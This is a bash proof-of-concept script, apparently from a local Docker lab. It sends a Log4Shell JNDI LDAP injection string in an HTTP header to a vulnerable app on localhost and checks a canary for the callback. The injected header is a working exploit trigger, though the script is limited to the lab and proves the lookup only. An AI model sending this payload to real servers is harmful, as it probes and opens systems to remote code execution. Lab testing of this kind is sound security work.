#!/usr/bin/env bash
set -euo pipefail
SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
MODULE_DIR="$(cd -- "$SCRIPT_DIR/.." && pwd)"
cd "$MODULE_DIR"
EVENTS="$MODULE_DIR/reports/runtime/ldap-callbacks.jsonl"
mkdir -p "$MODULE_DIR/reports/runtime"
: > "$EVENTS"
printf '\n[PoC] Sending a JNDI LDAP lookup to the vulnerable application...\n'
printf '[PoC] Target: http://127.0.0.1:8081/ (local Docker lab only)\n'
HTTP_STATUS="$(curl --silent --show-error --output /tmp/log4shell-vulnerable-response.txt \
  --write-out '%{http_code}' --max-time 8 \
  -H 'X-Api-Version: ${jndi:ldap://ldap-canary:1389/a}' \
  http://127.0.0.1:8081/ || true)"
printf '[PoC] HTTP response: %s\n' "$HTTP_STATUS"
for _ in {1..5}; do
  [[ -s "$EVENTS" ]] && break
  sleep 1
done
if [[ ! -s "$EVENTS" ]]; then
  echo '[PoC] FAIL: no LDAP callback was recorded.' >&2
  echo '[PoC] Inspect: docker compose logs ldap-canary vulnerable' >&2
  exit 1
fi
printf '[PoC] SUCCESS: LDAP callback recorded by the local canary:\n'
cat "$EVENTS"
cp "$EVENTS" "$MODULE_DIR/reports/scans/ldap-callback-evidence.jsonl"
printf '[PoC] This test proves the JNDI lookup/callback only. The canary returns no object and executes no command.\n'
